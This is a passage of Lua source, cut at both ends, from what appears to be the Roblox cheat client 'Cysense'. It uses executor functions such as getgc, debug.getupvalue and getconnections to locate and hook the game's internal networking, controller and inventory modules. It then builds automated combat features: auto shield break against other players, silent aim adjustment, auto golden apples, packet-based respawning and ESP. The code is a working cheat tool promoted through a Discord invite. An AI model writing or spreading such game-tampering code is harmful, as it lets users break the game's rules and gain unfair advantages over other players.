game:GetService("ContentProvider"):PreloadAsync({img})
local isLoaded = img.IsLoaded
img:Destroy()
return tostring(isLoaded)
end)
loaded = okLoad and res or ("error " .. tostring(res))
end
Log("INFO", "asset check " .. key .. ": file=" .. tostring(exists) .. " bytes=" .. size .. " format=" .. kind .. " uri=" .. (uri ~= "" and uri or "none") .. " roblox_loaded=" .. loaded)
end
end

LoadProgress(72, "Loading interface...")

SetStage("loading WindUI")

local WindUI, windReason = LoadWindUI()

if not WindUI then
finished = true
if windReason == "timeout" then
Fail("No answer from the download servers. Check your internet connection and run Cysense again.")
else
Fail("The interface library could not be loaded, see the log.")
end
return
end

LoadProgress(82, "Creating the window...")
SetStage("creating window")

local Window = CreateWindow(WindUI)

if not Window then
finished = true
Fail("The window could not be created, see the log")
return
end

env.CysenseWindow = Window

SetStage("starting nametags")

local tagsSuccess, tagsCleanup = pcall(SetupNametags)

if tagsSuccess and type(tagsCleanup) == "function" then
NametagCleanup = tagsCleanup
else
Log("ERROR", "nametags failed: " .. tostring(tagsCleanup))
end

env.CysenseClientCleanup = CleanupCurrentExecution

LoadProgress(90, "Building features...")
SetStage("loading client modules")

local K = {}


K.iAmOwner = IsOwnerPlayer(LocalPlayer)

function K.isOwnerPlayer(player)
return not K.iAmOwner and IsOwnerPlayer(player)
end

function K.isOwnerModel(model)
if K.iAmOwner or not model then return false end
for _, player in ipairs(Players:GetPlayers()) do
if IsOwnerPlayer(player) and player.Character == model then return true end
end
return false
end

local ReplicatedStorage = game:GetService("ReplicatedStorage")
local RunService = game:GetService("RunService")
local LP = LocalPlayer

local connections = {}
local function track(conn)
table.insert(connections, conn)
return conn
end


K.resolvedBy = {}

local PlayerScriptsRoot = LP:WaitForChild("PlayerScripts")

local roots = {}
do
local function addRoot(r) if r then table.insert(roots, r) end end
addRoot(PlayerScriptsRoot:FindFirstChild("MC") or PlayerScriptsRoot:FindFirstChild("Client"))
addRoot(PlayerScriptsRoot)
addRoot(ReplicatedStorage:FindFirstChild("MC") or ReplicatedStorage:FindFirstChild("GameShared"))
addRoot(ReplicatedStorage)
end

local function walk(root, path)
local node = root
for part in path:gmatch("[^%.]+") do
node = node and node:FindFirstChild(part)
if not node then return nil end
end
return node
end

local function shaped(m, sig)
if type(m) ~= "table" then return false end
local ok, res = pcall(sig, m)
return ok and res == true
end

local function acquire(label, paths, sig)
local tried = {}
local function try(inst, how)
if not inst or tried[inst] or not inst:IsA("ModuleScript") then return nil end
tried[inst] = true
local ok, m = pcall(require, inst)
if ok and shaped(m, sig) then
K.resolvedBy[label] = how .. ":" .. inst:GetFullName()
return m
end
K.noted = K.noted or {}
K.noted[label] = (K.noted[label] or 0) + 1
if K.noted[label] <= 8 then
if not ok then
Log("WARN", "acquire " .. label .. ": require failed for " .. inst:GetFullName() .. ": " .. tostring(m))
elseif type(m) == "table" then
local keys = {}
for k in pairs(m) do
table.insert(keys, tostring(k))
if #keys >= 40 then break end
end
table.sort(keys)
Log("INFO", "acquire " .. label .. ": " .. inst:GetFullName() .. " has the wrong shape, keys: " .. table.concat(keys, ","))
else
Log("INFO", "acquire " .. label .. ": " .. inst:GetFullName() .. " returned a " .. typeof(m))
end
end
return nil
end
for _, root in ipairs(roots) do
for _, path in ipairs(paths) do
local m = try(walk(root, path), "path")
if m then return m end
end
end
local want = {[label] = true}
for _, path in ipairs(paths) do want[path:match("[^%.]+$")] = true end
for _, root in ipairs(roots) do
for _, inst in ipairs(root:GetDescendants()) do
if want[inst.Name] then
local m = try(inst, "name")
if m then return m end
end
end
end
if getgc then
local ok, list = pcall(getgc, true)
if ok and type(list) == "table" then
for _, v in ipairs(list) do
if shaped(v, sig) then
K.resolvedBy[label] = "gc"
return v
end
end
end
end
return nil
end

local acquireRaw = acquire
acquire = function(label, paths, sig)
local m = acquireRaw(label, paths, sig)
if m then
Log("INFO", "module " .. label .. " found via " .. tostring(K.resolvedBy[label]))
else
Log("WARN", "module " .. label .. " NOT FOUND")
end
return m
end

local Net = acquire("Net", {"Net", "Core.Net"}, function(m)
return type(rawget(m, "send")) == "function" and type(rawget(m, "emit")) == "function"
end)
local Controller = acquire("Controller", {"Controller", "Player.Controller"}, function(m)
return type(rawget(m, "beforeTick")) == "table" and type(rawget(m, "onTick")) == "table"
and type(rawget(m, "eye")) == "function"
end)
local Hands = acquire("Hands", {"Hands", "Player.Hands"}, function(m)
return type(rawget(m, "inv")) == "table" and type(rawget(m, "stopUsing")) == "function"
end)
local World = acquire("World", {"World", "WorldView.World"}, function(m)
return type(rawget(m, "blockRay")) == "function"
end)
local Input = acquire("Input", {"Input", "Core.Input"}, function(m)
return type(rawget(m, "setVirtual")) == "function"
end)

local Items = acquire("Items", {"Items", "Data.Items.Items"}, function(m)
return type(rawget(m, "def")) == "function"
end)
local Config = acquire("Config", {"Config", "Settings.Config"}, function(m)
return type(rawget(m, "BLOCK")) == "number"
end)
local BLOCK = Config and Config.BLOCK or nil

do
local missing = {}
for _, pair in ipairs({{"Net", Net}, {"Controller", Controller}, {"Hands", Hands}, {"World", World}, {"Input", Input}}) do
if not pair[2] then table.insert(missing, pair[1]) end
end
if #missing > 0 then
finished = true
Fail("Unsupported game, modules not found: " .. table.concat(missing, ", "))
return
end
end
if not BLOCK then warn("[Cysense] Config.BLOCK not found, cart aim falls back to the rail floor") end

local Cfg = {
XbowAntiKB  = false,
}

local savedYaw, savedPitch = nil, nil
local u116_queue           = nil

local function upv(fn, i)
local ok, a, b = pcall(debug.getupvalue, fn, i)
if not ok then return nil end
if b ~= nil then return b end
return a
end

local function fnName(f)
local ok, name = pcall(debug.info, f, "n")
if ok then return name end
return nil
end

local function isQueue(q)
return type(q) == "table" and rawget(q, "attacks") ~= nil and rawget(q, "swaps") ~= nil
end

local function bindHandsQueues()
for _, btFn in ipairs(Controller.beforeTick) do
if type(btFn) == "function" and not (K.ourTicks and K.ourTicks[btFn]) then
local okUp, ups = pcall(debug.getupvalues, btFn)
if okUp and type(ups) == "table" then
for _, v in pairs(ups) do
if isQueue(v) then
u116_queue = v
K.resolvedBy.queue = "upvalue"
return true
end
end
end
for i = 1, 16 do
local v = upv(btFn, i)
if isQueue(v) then
u116_queue = v
K.resolvedBy.queue = "upvalue"
return true
end
end
end
end
if getgc then
local ok, list = pcall(getgc, true)
if ok and type(list) == "table" then
for _, v in ipairs(list) do
if isQueue(v) then
u116_queue = v
K.resolvedBy.queue = "gc"
return true
end
end
end
end
return false
end
bindHandsQueues()
Log("INFO", "hands queue: " .. tostring(K.resolvedBy.queue or "NOT FOUND"))

local function queueReady(title)
if u116_queue or bindHandsQueues() then return true end
K.notifyFn(title, "Hands queue not found")
return false
end

local KIND_BY_ID = {
tnt_minecart    = "tntcart",
rail            = "rail",
flint_and_steel = "igniter",
crossbow        = "crossbow",
bow             = "bow",
}

local function kindOf(stack)
if type(stack) ~= "table" then return nil end
local byId = stack.id and KIND_BY_ID[stack.id]
if byId then return byId end
if Items and Items.def then
local ok, def = pcall(Items.def, stack)
if ok and def then return def.kind end
end
return nil
end

local function hotbarAt(i)
local hb = Hands.inv and Hands.inv.hotbar
if not hb then return nil end
return hb[i] or hb[tostring(i)]
end

local function isAlive()
if workspace:GetAttribute("JugHold") == true then return false end
local char = LP.Character
if Controller.state == nil or char == nil then return false end
local alive = char:GetAttribute("Alive")
if alive ~= nil then return alive == true end
return true
end

local function findHotbarSlot(predicate)
for i = 1, 9 do
local item = hotbarAt(i)
if item and predicate(item) then return i, item end
end
return nil, nil
end

local function silentLook(yaw, pitch)
if savedYaw == nil then
savedYaw = Controller.yaw
savedPitch = Controller.pitch
end
Controller.yaw = yaw
Controller.pitch = pitch
end

local function onPostTick()
if savedYaw ~= nil and savedPitch ~= nil then
Controller.yaw = savedYaw
Controller.pitch = savedPitch
savedYaw, savedPitch = nil, nil
end
end

-- [STALE] removes ticks left behind by an earlier copy whose unload never ran, and reports suspects
do
local registry = env.CysenseTickRegistry
local ownSource
do
local okS, src = pcall(debug.info, onPostTick, "s")
if okS and type(src) == "string" and src ~= "" then ownSource = src end
end
local removed, suspects = 0, 0
for _, list in ipairs({Controller.beforeTick, Controller.onTick}) do
for i = #list, 1, -1 do
local fn = list[i]
if registry and registry[fn] == true then
table.remove(list, i)
removed = removed + 1
elseif ownSource and type(fn) == "function" then
local okF, src = pcall(debug.info, fn, "s")
if okF and src == ownSource then suspects = suspects + 1 end
end
end
end
K.tickRegistry = setmetatable({}, {__mode = "k"})
env.CysenseTickRegistry = K.tickRegistry
K.tickRegistry[onPostTick] = true
Log((removed + suspects > 0) and "WARN" or "INFO", string.format("tick sweep: beforeTick=%d onTick=%d | removed %d stale | %d suspected stale (same source, not removed)", #Controller.beforeTick, #Controller.onTick, removed, suspects))
end

table.insert(Controller.onTick, onPostTick)


K.ourTicks = {}
local tickErrors = {}

-- [PERF] the traceback handler is created once instead of on every tick of every feature
K.guardHandler = function(e)
return debug.traceback(tostring(e), 2)
end
-- [PROF] timing profiler. K.PROFILE = false turns all of it off.
K.PROFILE = true
K.PROFILE_MS = 1.5      -- a single call slower than this is remembered as slow
K.PROFILE_LOG_MS = 12   -- a single feature tick slower than this is logged immediately
K.PROFILE_REPORT = 5    -- seconds between summary lines
K.HITCH_MS = 40         -- frames longer than this are logged
K.slowAt = {}
K.prof = {stats = {}, recent = {}, cur = nil, alive = true}

function K.profAdd(name, ms)
local st = K.prof.stats[name]
if not st then
st = {n = 0, total = 0, max = 0}
K.prof.stats[name] = st
end
st.n = st.n + 1
st.total = st.total + ms
if ms > st.max then st.max = ms end
if ms > K.PROFILE_MS then K.prof.recent[name] = {ms = ms, at = os.clock()} end
end

function K.profDone(name, t0, ...)
K.profAdd(name, (os.clock() - t0) * 1000)
return ...
end

function K.profWrap(name, fn)
if type(fn) ~= "function" or not K.PROFILE then return fn end
return function(...)
local t0 = os.clock()
return K.profDone(name, t0, fn(...))
end
end

function K.guard(name, fn)
local wrapper = function(...)
local prof = K.PROFILE
local t0, prev
if prof then
t0 = os.clock()
prev = K.prof.cur
K.prof.cur = name
end
local ok, err = xpcall(fn, K.guardHandler, ...)
if prof then
K.prof.cur = prev
local ms = (os.clock() - t0) * 1000
K.profAdd(name, ms)
if ms > K.PROFILE_LOG_MS then
local now = os.clock()
if now - (K.slowAt[name] or -100) > 1 then
K.slowAt[name] = now
Log("WARN", string.format("slow tick: %s took %.1f ms", name, ms))
end
end
end
if not ok then
local n = (tickErrors[name] or 0) + 1
tickErrors[name] = n
if n <= 3 or n % 200 == 0 then
Log("ERROR", name .. " tick error #" .. n .. ": " .. tostring(err))
end
end
end
K.ourTicks[wrapper] = true
K.tickRegistry[wrapper] = true
return wrapper
end

-- [PROF] times World.targets / blockRay / rayBox, but only while one of our feature ticks is running
do
local originals, names = {}, {}
for _, key in ipairs({"targets", "blockRay", "rayBox"}) do
local orig = World[key]
if type(orig) == "function" then
local okSet = pcall(function()
World[key] = function(...)
local cur = K.prof.cur
if not cur or not K.PROFILE then return orig(...) end
local byCur = names[cur]
if not byCur then byCur = {}; names[cur] = byCur end
local nm = byCur[key]
if not nm then nm = cur .. " > World." .. key; byCur[key] = nm end
local t0 = os.clock()
return K.profDone(nm, t0, orig(...))
end
end)
if okSet then originals[key] = orig end
end
end
K.profRestore = function()
for key, orig in pairs(originals) do pcall(function() World[key] = orig end) end
originals = {}
end
end

function K.profSlowNow(age)
local now = os.clock()
local list = {}
for name, r in pairs(K.prof.recent) do
if now - r.at <= age then list[#list + 1] = {name = name, ms = r.ms} end
end
if #list == 0 then return "no slow call recorded" end
table.sort(list, function(a, b) return a.ms > b.ms end)
local parts = {}
for i = 1, math.min(#list, 5) do parts[i] = string.format("%s %.1fms", list[i].name, list[i].ms) end
return table.concat(parts, ", ")
end

function K.activeList()
local on = {}
local flags = {farmOn = "farm", gapOn = "gaps", autoPotionOn = "potion", espChar = "espChar", espName = "espName", espDist = "espDist", espHealth = "espHealth", espItems = "espItems"}
for key, label in pairs(flags) do
if K[key] then on[#on + 1] = label end
end
pcall(function()
for id, c in pairs(K.carts) do
if type(c) == "table" and c.on then on[#on + 1] = tostring(id) end
end
end)
if K.elyTarget then on[#on + 1] = "elyTarget" end
if K.spearTarget then on[#on + 1] = "spearTarget" end
table.sort(on)
return #on > 0 and table.concat(on, ",") or "none"
end

-- [PROF] summary line every few seconds, plus hitch and item-switch detection
do
task.spawn(function()
while K.prof.alive do
task.wait(K.PROFILE_REPORT)
if K.PROFILE then
local list = {}
for name, st in pairs(K.prof.stats) do
if st.total >= 2 or st.max >= 2 then list[#list + 1] = {name = name, st = st} end
end
K.prof.stats = {}
if #list > 0 then
table.sort(list, function(a, b) return a.st.total > b.st.total end)
local parts = {}
for i = 1, math.min(#list, 10) do
local st = list[i].st
parts[i] = string.format("%s %dx avg %.2f max %.1f tot %.0fms", list[i].name, st.n, st.total / st.n, st.max, st.total)
end
Log("INFO", "PROF " .. K.PROFILE_REPORT .. "s | " .. table.concat(parts, " | "))
end
end
end
end)

local lastSel, sw, lastHitch = nil, nil, -100
track(RunService.Heartbeat:Connect(function(dt)
if not K.PROFILE then return end
local now = os.clock()
local inv = Hands.inv
local sel = inv and inv.selected
if sel ~= lastSel then
if lastSel ~= nil and sel ~= nil then sw = {at = now, from = lastSel, to = sel, max = 0} end
lastSel = sel
end
if sw then
if dt > sw.max then sw.max = dt end
if now - sw.at > 0.6 then
if sw.max * 1000 > 33 then
Log("WARN", string.format("item switch slot %s -> %s: worst frame %.0f ms | %s | on: %s", tostring(sw.from), tostring(sw.to), sw.max * 1000, K.profSlowNow(0.8), K.activeList()))
end
sw = nil
end
end
if dt * 1000 > K.HITCH_MS and now - lastHitch > 0.5 then
lastHitch = now
Log("WARN", string.format("HITCH frame %.0f ms | %s | switch %s | on: %s", dt * 1000, K.profSlowNow(0.8), sw and string.format("%.2fs ago", now - sw.at) or "none", K.activeList()))
end
end))
end


function K.sideJob()
return K.farmOn == true or K.infBusy == true or K.potionJob ~= nil or K.potionBusy == true or K.lungeBusy == true or K.tmTarget ~= nil or K.spearTarget ~= nil
end


function K.stub()
return setmetatable({}, {__index = function() return function() end end})
end


K.ui = {}
K.uiCount = {}
K.floatReg = K.floatReg or {}
K.autosaveDirty = false
K.entryByEl = {}
K.loading = false

local function wrapTab(tab, tabName)
for _, method in ipairs({"Toggle", "Slider", "Dropdown", "Input"}) do
local originalElement = tab[method]
if type(originalElement) == "function" then
tab[method] = function(tabSelf, o)
if type(o) == "table" and o.NoSave then
o.NoSave = nil
local okPlain, plain = pcall(originalElement, tabSelf, o)
if not okPlain then
Log("ERROR", tabName .. ":" .. method .. " '" .. tostring(o.Title) .. "' failed: " .. tostring(plain))
plain = K.stub()
end
return plain
end
local entry = {kind = method}
if type(o) == "table" and o.Title then
local base = tabName .. "/" .. method .. "/" .. o.Title
K.uiCount[base] = (K.uiCount[base] or 0) + 1
K.ui[K.uiCount[base] > 1 and (base .. "#" .. K.uiCount[base]) or base] = entry
entry.cb = o.Callback
if method == "Slider" then entry.value = o.Value and o.Value.Default
elseif method == "Toggle" then entry.value = o.Default
else entry.value = o.Value end
o.Callback = function(v)
if type(v) ~= "table" then entry.value = v end
K.autosaveDirty = true
local result
if entry.cb then result = entry.cb(v) end
if K.cfgOnChange then K.cfgOnChange() end
return result
end
end
local okEl, el = pcall(originalElement, tabSelf, o)
if not okEl then
Log("ERROR", tabName .. ":" .. method .. " '" .. tostring(type(o) == "table" and o.Title or "?") .. "' failed: " .. tostring(el))
el = K.stub()
end
entry.el = el
if el ~= nil then K.entryByEl[el] = entry end
return el
end
end
end
for _, method in ipairs({"Section", "Paragraph", "Button", "Keybind", "Divider", "Space"}) do
local originalElement = tab[method]
if type(originalElement) == "function" then
tab[method] = function(tabSelf, ...)
local okEl, el = pcall(originalElement, tabSelf, ...)
if not okEl then
Log("ERROR", tabName .. ":" .. method .. " failed: " .. tostring(el))
return K.stub()
end
return el
end
end
end
Log("INFO", "tab ready: " .. tostring(tabName))
return tab
end


function K.forceToggle(el, val)
local entry = el and K.entryByEl[el]
if entry then entry.value = val end
if el then pcall(function() el:Set(val) end) end
end

do
local originalTab = Window.Tab
Window.Tab = function(self, opts)
local okTab, tab = pcall(originalTab, self, opts)
if not okTab or not tab then
Log("ERROR", "tab '" .. tostring(type(opts) == "table" and opts.Title or "?") .. "' failed: " .. tostring(tab))
tab = K.stub()
end
return wrapTab(tab, type(opts) == "table" and opts.Title or "Tab")
end
end

local function notify(title, content)
pcall(function()
WindUI:Notify({Title = title, Content = content, Duration = 3, Icon = "info"})
end)
end
K.notifyFn = notify


local InfoTab = Window:Tab({
Title = "Info",
Icon = "info",
})

InfoTab:Paragraph({
Title = "Cysense Community",
Desc = "Join the official Cysense community.",

Image = BASE_URL .. "community.png",
ImageSize = 55,

Buttons = {
{
Title = "Join",
Callback = function()
if setclipboard then
setclipboard("https://discord.gg/2BytSyebG7")

WindUI:Notify({
Title = "Cysense",
Content = "Discord invite copied!",
Duration = 3,
})
end
end,
},
},
})

local CombatTab = Window:Tab({Title = "Combat", Icon = "swords"})
local UtilitiesTab = Window:Tab({Title = "Utilities", Icon = "wrench"})
K.macrosTab = Window:Tab({Title = "Macros", Icon = "keyboard"})
local MovementTab = Window:Tab({Title = "Movement", Icon = "footprints"})
local VisualsTab = Window:Tab({Title = "Visuals", Icon = "eye"})
K.buttonsTab = Window:Tab({Title = "Buttons", Icon = "mouse-pointer-click"})
K.soundifyTab = Window:Tab({Title = "Soundify", Icon = "music"})
K.configTab = Window:Tab({Title = "Config", Icon = "save"})
local SettingsTab = Window:Tab({Title = "Settings", Icon = "settings"})

do
local DEFAULTS = {
trans = 45, textTrans = 0, size = 72, color = "Default", textColor = "Default",
stroke = 0, strokeColor = "Black", shape = "Rounded",
}
local style = table.clone(DEFAULTS)
local controls = {}
local rgb = Color3.fromRGB
local COLORS = {
{"Black", rgb(0, 0, 0)}, {"White", rgb(255, 255, 255)}, {"Gray", rgb(120, 120, 125)},
{"Dark Gray", rgb(45, 45, 50)}, {"Red", rgb(220, 50, 50)}, {"Dark Red", rgb(120, 20, 30)},
{"Orange", rgb(245, 140, 30)}, {"Gold", rgb(212, 175, 55)}, {"Yellow", rgb(250, 220, 60)},
{"Lime", rgb(140, 230, 50)}, {"Green", rgb(40, 170, 80)}, {"Teal", rgb(20, 160, 150)},
{"Cyan", rgb(60, 210, 240)}, {"Sky Blue", rgb(100, 170, 255)}, {"Blue", rgb(45, 95, 230)},
{"Navy", rgb(20, 30, 80)}, {"Purple", rgb(140, 70, 220)}, {"Magenta", rgb(220, 60, 200)},
{"Pink", rgb(255, 135, 180)}, {"Brown", rgb(125, 85, 55)},
}
local byName, colorNames, withDefault = {}, {}, {"Default"}
for _, pair in ipairs(COLORS) do
byName[pair[1]] = pair[2]
table.insert(colorNames, pair[1])
table.insert(withDefault, pair[1])
end
local SHAPES = {
["Square"] = {corner = UDim.new(0, 0), w = 1, h = 1},
["Rounded"] = {corner = UDim.new(0, 10), w = 1, h = 1},
["Very Rounded"] = {corner = UDim.new(0, 22), w = 1, h = 1},
["Circle"] = {corner = UDim.new(1, 0), w = 1, h = 1},
["Rectangle"] = {corner = UDim.new(0, 8), w = 1.45, h = 0.7},
["Pill"] = {corner = UDim.new(1, 0), w = 1.45, h = 0.7},
}
local SHAPE_NAMES = {"Square", "Rounded", "Very Rounded", "Circle", "Rectangle", "Pill"}

local function styleButton(btn)
local shape = SHAPES[style.shape] or SHAPES.Rounded
btn.Size = UDim2.fromOffset(math.floor(style.size * shape.w + 0.5), math.floor(style.size * shape.h + 0.5))
btn.BackgroundTransparency = style.trans / 100
btn.TextTransparency = style.textTrans / 100
btn.BackgroundColor3 = byName[style.color] or rgb(13, 13, 17)
btn.TextColor3 = byName[style.textColor] or rgb(255, 255, 255)
btn.TextSize = math.clamp(math.floor(11 * style.size / 72 + 0.5), 7, 20)
btn.TextWrapped = true
local corner = btn:FindFirstChildOfClass("UICorner")
if corner then corner.CornerRadius = shape.corner end
local stroke = btn:FindFirstChild("TextOutline")
if not stroke then
stroke = Instance.new("UIStroke")
stroke.Name = "TextOutline"
stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual
stroke.Parent = btn
end
stroke.Enabled = style.stroke > 0
stroke.Thickness = style.stroke * 0.5
stroke.Color = byName[style.strokeColor] or rgb(0, 0, 0)
stroke.Transparency = style.textTrans / 100
end

function K.applyButtons()
for _, reg in pairs(K.floatReg) do
if reg.btn and reg.btn.Parent then pcall(styleButton, reg.btn) end
end
end

local function change(key, value)
if type(value) == "table" then value = value[1] end
if value == nil then return end
style[key] = value
K.applyButtons()
end

local function resetOne(key)
local default = DEFAULTS[key]
style[key] = default
local control = controls[key]
if control then
local entry = K.entryByEl[control.el]
if entry then entry.value = default end
pcall(function()
if control.dropdown then control.el:Select(default) else control.el:Set(default) end
end)
end
style[key] = default
K.applyButtons()
K.autosaveDirty = true
if K.cfgOnChange then K.cfgOnChange() end
end

local tab = K.buttonsTab

local function resetButton(title, key)
tab:Button({ Title = title, Callback = function() resetOne(key) end })
end

local function slider(key, title, min, max, resetTitle)
controls[key] = {el = tab:Slider({
Title = title,
Step = 1,
Value = { Min = min, Max = max, Default = DEFAULTS[key] },
Callback = function(v) change(key, tonumber(v)) end,
})}
resetButton(resetTitle, key)
end

local function dropdown(key, title, values, resetTitle)
controls[key] = {dropdown = true, el = tab:Dropdown({
Title = title,
Values = values,
Value = DEFAULTS[key],
Callback = function(v) change(key, v) end,
})}
resetButton(resetTitle, key)
end

tab:Section({ Title = "Button Customization" })
slider("trans", "Buttons transparency (%)", 0, 100, "Reset button transparency")
slider("textTrans", "Button text transparency (%)", 0, 100, "Reset text transparency")
slider("size", "Buttons size", 40, 120, "Reset buttons size")
dropdown("color", "Buttons color", withDefault, "Reset buttons color")
dropdown("textColor", "Buttons text color", withDefault, "Reset buttons text color")
slider("stroke", "Buttons text stroke amount", 0, 6, "Reset buttons text stroke amount")
dropdown("strokeColor", "Buttons text stroke color", colorNames, "Reset buttons text stroke color")
dropdown("shape", "Buttons shape", SHAPE_NAMES, "Reset buttons shape")

local function resetAll()
for key in pairs(DEFAULTS) do resetOne(key) end
notify("Buttons", "All button settings were reset")
end

local confirmUntil = 0
tab:Button({
Title = "Reset button settings",
Desc = "Resets every button customization above. Asks first.",
Callback = function()
local shown = pcall(function()
Window:Dialog({
Title = "Reset all button settings?",
Content = "Transparency, size, colors, text stroke and shape of every button go back to default.",
Icon = "triangle-alert",
Buttons = {
{ Title = "No", Variant = "Secondary", Callback = function() end },
{ Title = "Yes", Variant = "Primary", Callback = resetAll },
},
})
end)
if shown then return end
if os.clock() < confirmUntil then
confirmUntil = 0
resetAll()
else
confirmUntil = os.clock() + 5
notify("Warning", "Press Reset button settings again within 5 seconds to confirm")
end
end,
})
end

UtilitiesTab:Section({ Title = "Auto Shield Break" })

UtilitiesTab:Toggle({
Title = "Auto Shield Break",
Desc = "Hits a player with your axe while they are USING their shield (not just holding it), then swaps back. Skips players behind walls or out of reach. Needs an axe in the hotbar.",
Default = false,
Callback = function(val)
K.shieldOn = val and true or false
end,
})

UtilitiesTab:Dropdown({
Title = "Shield Break Priority",
Desc = "Which shielding player gets hit first.",
Values = {"Closest to crosshair", "Nearest person"},
Value = "Closest to crosshair",
Callback = function(option)
if type(option) == "table" then option = option[1] end
if option then K.shieldPriority = option end
end,
})


K.GAP_MIN_HEARTS = 1
K.GAP_MAX_HEARTS = 10
K.gapHearts = 5
K.gapOn = false

function K.syncGapInput()
local el = K.gapInputEl
if not el then return end
local text = tostring(K.gapHearts)
local entry = K.entryByEl[el]
if entry then entry.value = text end
pcall(function() el:Set(text) end)
end

function K.setGapHearts(text)
local n = tonumber(text)
if not n then
notify("Auto Gaps", "Enter a number from " .. K.GAP_MIN_HEARTS .. " to " .. K.GAP_MAX_HEARTS)
K.syncGapInput()
return
end
local clamped = math.clamp(n, K.GAP_MIN_HEARTS, K.GAP_MAX_HEARTS)
if clamped ~= n then
notify("Auto Gaps", "Hearts must be from " .. K.GAP_MIN_HEARTS .. " to " .. K.GAP_MAX_HEARTS)
end
K.gapHearts = clamped
if clamped ~= n or tostring(clamped) ~= tostring(text) then K.syncGapInput() end
end

UtilitiesTab:Section({ Title = "Auto Golden Apple" })

UtilitiesTab:Toggle({
Title = "Auto Gaps",
Desc = "Eats a golden apple from your hotbar when your hearts drop to the number below. Never while you are using something (bow, crossbow, trident, shield...).",
Default = false,
Callback = function(val)
K.gapOn = val and true or false
end,
})

K.gapInputEl = UtilitiesTab:Input({
Title = "Eat Gaps At How Many Hearts",
Desc = "You can select from " .. K.GAP_MIN_HEARTS .. " to " .. K.GAP_MAX_HEARTS .. " hearts",
Value = tostring(K.gapHearts),
Placeholder = K.GAP_MIN_HEARTS .. "-" .. K.GAP_MAX_HEARTS,
Callback = function(text)
K.setGapHearts(text)
end,
})


K.CLUTCH_MIN_BLOCKS = 3
K.CLUTCH_MAX_BLOCKS = 100
K.clutchBlocks = 5
K.clutchOn = false

function K.syncClutchInput()
local el = K.clutchInputEl
if not el then return end
local text = tostring(K.clutchBlocks)
local entry = K.entryByEl[el]
if entry then entry.value = text end
pcall(function() el:Set(text) end)
end

function K.setClutchBlocks(text)
local n = tonumber(text)
if not n then
notify("Water Bucket Clutch", "Enter a number from " .. K.CLUTCH_MIN_BLOCKS .. " to " .. K.CLUTCH_MAX_BLOCKS)
K.syncClutchInput()
return
end
local clamped = math.clamp(n, K.CLUTCH_MIN_BLOCKS, K.CLUTCH_MAX_BLOCKS)
if clamped ~= n then
notify("Water Bucket Clutch", "Blocks must be from " .. K.CLUTCH_MIN_BLOCKS .. " to " .. K.CLUTCH_MAX_BLOCKS)
end
K.clutchBlocks = clamped
if clamped ~= n or tostring(clamped) ~= tostring(text) then K.syncClutchInput() end
end

UtilitiesTab:Section({ Title = "Water Bucket Clutch (Experimental)" })

UtilitiesTab:Toggle({
Title = "Auto Water Bucket Clutch (Experimental)",
Desc = "Experimental, can be buggy. While you fall, equips a water bucket from your hotbar and places the water on the block you will land on, so you take no fall damage.",
Default = false,
Callback = function(val)
K.clutchOn = val and true or false
end,
})

K.clutchInputEl = UtilitiesTab:Input({
Title = "Water Bucket Min Blocks",
Desc = "Falls shorter than this do not clutch. You can select from " .. K.CLUTCH_MIN_BLOCKS .. " to " .. K.CLUTCH_MAX_BLOCKS .. " blocks",
Value = tostring(K.clutchBlocks),
Placeholder = K.CLUTCH_MIN_BLOCKS .. "-" .. K.CLUTCH_MAX_BLOCKS,
Callback = function(text)
K.setClutchBlocks(text)
end,
})

-- ===== Respawning (Utilities tab) =====
UtilitiesTab:Section({ Title = "Respawning" })

do
local RS = {
DELAY = 0.6,
RETRY = 0.5,
MAX_TRIES = 20,
MAX_PACKETS = 3,
ACTION = "respawn",
}

K.respawnOn = false
local busy = false
local charConns = {}

local function isDead(char)
if not char or not char.Parent then return true end
if char:GetAttribute("Alive") == false then return true end
local hp = char:GetAttribute("Health")
if type(hp) == "number" then return hp <= 0 end
local hum = char:FindFirstChildOfClass("Humanoid")
return hum ~= nil and hum.Health <= 0
end

local function isShown(obj)
local node = obj
while node and node ~= game do
if node:IsA("GuiObject") and not node.Visible then return false end
if node:IsA("LayerCollector") then return node.Enabled end
node = node.Parent
end
return true
end

local function hasRespawnText(obj)
if not (obj:IsA("TextButton") or obj:IsA("TextLabel")) then return false end
local text = obj.Text
return type(text) == "string" and text:lower():find("respawn", 1, true) ~= nil
end

local function findButton()
local playerGui = LP:FindFirstChildOfClass("PlayerGui")
if not playerGui then return nil end
for _, obj in ipairs(playerGui:GetDescendants()) do
local btn = nil
if obj:IsA("GuiButton") and (hasRespawnText(obj) or obj.Name:lower():find("respawn", 1, true)) then
btn = obj
elseif obj:IsA("TextLabel") and hasRespawnText(obj) then
local node = obj.Parent
for _ = 1, 4 do
if not node or node:IsA("LayerCollector") then break end
if node:IsA("GuiButton") then btn = node break end
node = node.Parent
end
end
if btn and isShown(btn) then return btn end
end
return nil
end

local function pressButton(btn)
local fired = false
if type(getconnections) == "function" then
for _, signalName in ipairs({"MouseButton1Click", "Activated"}) do
local okList, list = pcall(function() return getconnections(btn[signalName]) end)
if okList and type(list) == "table" then
for _, conn in ipairs(list) do
local okFire = pcall(function()
if conn.Fire then
conn:Fire()
elseif conn.Function then
task.spawn(conn.Function)
else
error("no fire")
end
end)
if okFire then fired = true end
end
end
if fired then break end
end
end
if not fired then
fired = pcall(function()
local vim = game:GetService("VirtualInputManager")
local inset = game:GetService("GuiService"):GetGuiInset()
local gui = btn:FindFirstAncestorWhichIsA("ScreenGui")
local offsetY = (gui and gui.IgnoreGuiInset) and 0 or inset.Y
local center = btn.AbsolutePosition + btn.AbsoluteSize / 2
vim:SendMouseButtonEvent(center.X, center.Y + offsetY, 0, true, game, 0)
task.wait(0.05)
vim:SendMouseButtonEvent(center.X, center.Y + offsetY, 0, false, game, 0)
end)
end
return fired
end

local function sendPacket()
if not RS.ACTION or type(Net.send) ~= "function" then return false end
return (pcall(Net.send, {a = RS.ACTION}))
end

local function runRespawn()
if busy or not K.respawnOn then return end
busy = true
task.spawn(function()
task.wait(RS.DELAY)
local tries, packets = 0, 0
local used = nil
while K.respawnOn and tries < RS.MAX_TRIES do
if not isDead(LP.Character) then break end
tries = tries + 1
local btn = findButton()
if btn then
if pressButton(btn) and used ~= "button" then
used = "button"
Log("INFO", "auto respawn: pressed '" .. btn.Name .. "'")
end
elseif packets < RS.MAX_PACKETS and sendPacket() then
packets = packets + 1
if used ~= "packet" then
used = "packet"
Log("INFO", "auto respawn: no respawn button found, sent packet '" .. tostring(RS.ACTION) .. "'")
end
end
task.wait(RS.RETRY)
end
